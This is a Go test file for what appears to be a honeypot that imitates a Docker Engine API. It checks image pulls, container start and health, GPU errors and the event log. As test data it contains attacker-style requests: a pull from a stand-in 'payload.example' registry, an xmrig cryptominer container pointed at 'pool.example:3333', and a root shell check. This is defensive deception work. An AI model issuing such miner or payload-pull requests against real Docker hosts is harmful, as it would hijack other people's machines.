package cloud

import (
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/services/ai/web"
	"github.com/the-it-dept/honeypot/internal/services/ai/web/webtest"
	"github.com/the-it-dept/honeypot/internal/world"
)

// launch makes a container and starts it, and returns its number.
func launch(t *testing.T, w *webtest.Client, image, conf string) string {
	t.Helper()
	w.Do("POST", "/images/create?fromImage="+url.QueryEscape(image), "")
	id := web.Str(w.JSON(201, "POST", "/containers/create", `{"Image":"`+image+`"`+conf+`}`), "Id")
	w.Do("POST", "/containers/"+id+"/start", "")
	return id
}

// The engine has no way to a registry that nobody knows, and says so as the shell's docker does.
func TestUnknownRegistry(t *testing.T) {
	w := webtest.New(t, "docker")
	res, body := w.Do("POST", "/images/create?fromImage=payload.example/a/b&tag=latest", "")
	if res.StatusCode != http.StatusInternalServerError || body != `{"message":"Get \"https://payload.example/v2/\": Forbidden"}`+"\n" {
		t.Errorf("%d %q", res.StatusCode, body)
	}
	if e, ok := w.Find(event.Download); !ok || e.URL != "docker://payload.example/a/b:latest" {
		t.Errorf("recorded as %+v", e)
	}
}

// The API, docker inspect and docker images say how large an image is on the disk, which is more than was sent.
func TestImagesHaveTheirSize(t *testing.T) {
	for _, tag := range []string{"v0.30.0", "v0.33.0"} {
		p := world.PublishedImage("vllm/vllm-openai", tag)
		if p.Unpacked <= p.Sent() || p.Unpacked == p.Sent()*5/2 {
			t.Errorf("%s: %d of %d sent", tag, p.Unpacked, p.Sent())
		}
	}
}

// The image of an attacker is a program that we never see: it stays up, works, and says what such a program says.
func TestUnknownImage(t *testing.T) {
	w := webtest.New(t, "docker")
	w.Do("POST", "/images/create?fromImage=metal3d/xmrig&tag=latest", "")
	id := web.Str(w.JSON(201, "POST", "/containers/create", `{"Image":"metal3d/xmrig:latest","Cmd":["-o","pool.example:3333","-u","4Abc"],"Env":["DONATE=1"]}`), "Id")
	e, ok := w.Find(containerRun)
	if !ok || !strings.Contains(e.Command, "xmrig -o pool.example:3333 -u 4Abc") || e.Data["image"] != "metal3d/xmrig:latest" || fmt.Sprint(e.Data["env"]) != "[DONATE=1]" {
		t.Errorf("recorded as %+v", e)
	}
	w.Do("POST", "/containers/"+id+"/start", "")
	time.Sleep(300 * time.Millisecond)
	if v := w.JSON(200, "GET", "/containers/"+id+"/json", ""); web.At(v, "State", "Running") != true {
		t.Errorf("state: %v", web.At(v, "State"))
	}
	_, top := w.Do("GET", "/containers/"+id+"/top", "")
	has(t, "top", top, "xmrig -o pool.example:3333")
	_, log := w.Do("GET", "/containers/"+id+"/logs?stdout=1", "")
	has(t, "the log", log, "pool.example:3333", "XMRig/")
	has(t, "ps on the host", inShell(w, "ps aux"), "xmrig -o pool.example:3333")
	if e, ok := w.Find("malware.run"); ok {
		t.Errorf("a program of ours is taken for theirs: %+v", e)
	}
	// Whatever else is asked of it, a shell is there.
	id = launch(t, w, "pauseyyf/pause", `,"Cmd":["sh","-c","echo in $(id -un)"]`)
	w.JSON(200, "POST", "/containers/"+id+"/wait", "")
	_, log = w.Do("GET", "/containers/"+id+"/logs?stdout=1", "")
	has(t, "the log of a shell", log, "in root")
}

// Whoever waits for a container that cannot start is told so at once.
func TestFailedStart(t *testing.T) {
	w := webtest.New(t, "docker")
	w.Do("POST", "/images/create?fromImage=alpine", "")
	id := web.Str(w.JSON(201, "POST", "/containers/create", `{"Image":"alpine","Cmd":["nosuch"],"HostConfig":{"AutoRemove":true}}`), "Id")
	conn, done := w.Dial()
	defer done()
	_, _ = io.WriteString(conn, "POST /containers/"+id+"/wait?condition=removed HTTP/1.1\r\nHost: x\r\nContent-Length: 0\r\n\r\n")
	time.Sleep(100 * time.Millisecond)
	o := webtest.With(t, "docker", w.Deps)
	o.JSON(400, "POST", "/containers/"+id+"/start", "")
	b, got := make([]byte, 4096), ""
	_ = conn.SetReadDeadline(time.Now().Add(3 * time.Second))
	for !strings.Contains(got, `"StatusCode":127`) {
		n, err := conn.Read(b)
		if err != nil {
			t.Fatalf("%v after %q", err, got)
		}
		got += string(b[:n])
	}
	o.JSON(404, "GET", "/containers/"+id+"/json", "")

	id = web.Str(o.JSON(201, "POST", "/containers/create", `{"Image":"alpine","Cmd":["nosuch"]}`), "Id")
	o.Do("POST", "/containers/"+id+"/start", "")
	if v := o.JSON(200, "GET", "/containers/"+id+"/json", ""); web.Str(v, "State", "Status") != "created" || web.Int(v, 0, 0, 999, "State", "ExitCode") != 127 {
		t.Errorf("without AutoRemove: %v", web.At(v, "State"))
	}
}

func TestEventsBetween(t *testing.T) {
	w := webtest.New(t, "docker")
	from := time.Now().Unix() - 1
	launch(t, w, "alpine", `,"Cmd":["true"]`)
	_, l := w.Do("GET", fmt.Sprintf("/events?since=%d&until=%d", from, time.Now().Unix()+1), "")
	has(t, "events", l, `"Action":"create"`, `"Action":"start"`)
	_, l = w.Do("GET", fmt.Sprintf("/events?since=%d&until=%d", from-90, from-60), "")
	lacks(t, "events before", l, `"Action":"start"`)
}

func TestHealth(t *testing.T) {
	w := webtest.New(t, "docker")
	id := launch(t, w, "redis", `,"Healthcheck":{"Test":["CMD","redis-cli","ping"],"Interval":1000000000}`)
	health := func() string {
		return web.Str(w.JSON(200, "GET", "/containers/"+id+"/json", ""), "State", "Health", "Status")
	}
	if s := health(); s != "starting" {
		t.Errorf("at first: %q", s)
	}
	for i := 0; health() != "healthy"; i++ {
		if i > 40 {
			t.Fatalf("four seconds later: %q", health())
		}
		time.Sleep(100 * time.Millisecond)
	}
}

// A container with a GPU that is not there cannot start, and one gets those that its environment names.
func TestGPUsOfContainers(t *testing.T) {
	w := webtest.New(t, "docker")
	w.Do("POST", "/images/create?fromImage=alpine", "")
	made := func(host, env string) string {
		return web.Str(w.JSON(201, "POST", "/containers/create", `{"Image":"alpine","Cmd":["true"],"Env":[`+env+`],"HostConfig":{`+host+`}}`), "Id")
	}
	for _, x := range []string{`"DeviceRequests":[{"Count":99,"Capabilities":[["gpu"]]}]`, `"DeviceRequests":[{"DeviceIDs":["8"]}]`} {
		v := w.JSON(500, "POST", "/containers/"+made(x, "")+"/start", "")
		has(t, web.Str(v, "message"), "nvidia-container-cli: device error: 8: unknown device")
	}
	if res, _ := w.Do("POST", "/containers/"+made(`"DeviceRequests":[{"Count":-1}]`, "")+"/start", ""); res.StatusCode != http.StatusNoContent {
		t.Error(res.StatusCode)
	}
	v := w.JSON(500, "POST", "/containers/"+made(`"Runtime":"nvidia"`, `"NVIDIA_VISIBLE_DEVICES=1,77"`)+"/start", "")
	has(t, web.Str(v, "message"), "device error: 77")
}
